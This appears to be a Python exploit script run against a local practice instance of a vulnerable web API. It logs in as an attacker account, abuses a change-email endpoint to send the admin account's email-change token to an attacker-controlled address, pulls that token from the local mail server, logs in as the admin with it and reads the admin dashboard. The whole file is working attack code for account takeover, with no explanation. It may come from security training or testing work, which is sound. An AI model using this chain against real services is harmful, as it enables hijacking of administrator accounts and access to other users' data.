import json, time, re, quopri, urllib.request, urllib.error
BASE = "http://127.0.0.1:8888"
MAIL = "http://127.0.0.1:8025"
def post(url, body, token=None):
    h = {"Content-Type": "application/json", "Accept": "application/json"}
    if token: h["Authorization"] = "Bearer " + token
    req = urllib.request.Request(url, data=json.dumps(body).encode(), headers=h, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=15) as r: return r.status, r.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
def get(url, token=None):
    h = {"Accept": "application/json"}
    if token: h["Authorization"] = "Bearer " + token
    with urllib.request.urlopen(urllib.request.Request(url, headers=h), timeout=15) as r: return r.status, r.read().decode()
s, b = post(BASE + "/identity/api/auth/login", {"email": "teste@teste.com", "password": "!123Qwerty"})
atk = json.loads(b)["token"]
print("login atacante:", s)
new_email = "attacker-change@teste.com"
s, b = post(BASE + "/identity/api/v2/user/change-email", {"old_email": "admin@example.com", "new_email": new_email}, atk)
print("change-email:", s, b[:160])
time.sleep(1)
s, b = get(MAIL + "/api/v2/messages")
token = None
for m in json.loads(b).get("items", []):
    to = m["Content"]["Headers"].get("To", [""])[0]
    subj = m["Content"]["Headers"].get("Subject", [""])[0]
    if to == new_email and "Change Email Token" in subj:
        dec = quopri.decodestring(m["Content"].get("Body", "").encode()).decode(errors="replace")
        mm = re.search(r"token:\s*(?:<b>)?([A-Za-z0-9]+)", dec)
        if mm: token = mm.group(1)
        if token: break
print("token extraido:", token)
s, b = post(BASE + "/identity/api/auth/v2.7/user/login-with-token", {"email": "admin@example.com", "token": token})
print("v2.7 login-with-token:", s, b[:160])
admin_jwt = json.loads(b).get("token") if s == 200 else None
if admin_jwt:
    s2, b2 = get(BASE + "/identity/api/v2/user/dashboard", admin_jwt)
    print("dashboard admin:", s2, b2[:200])
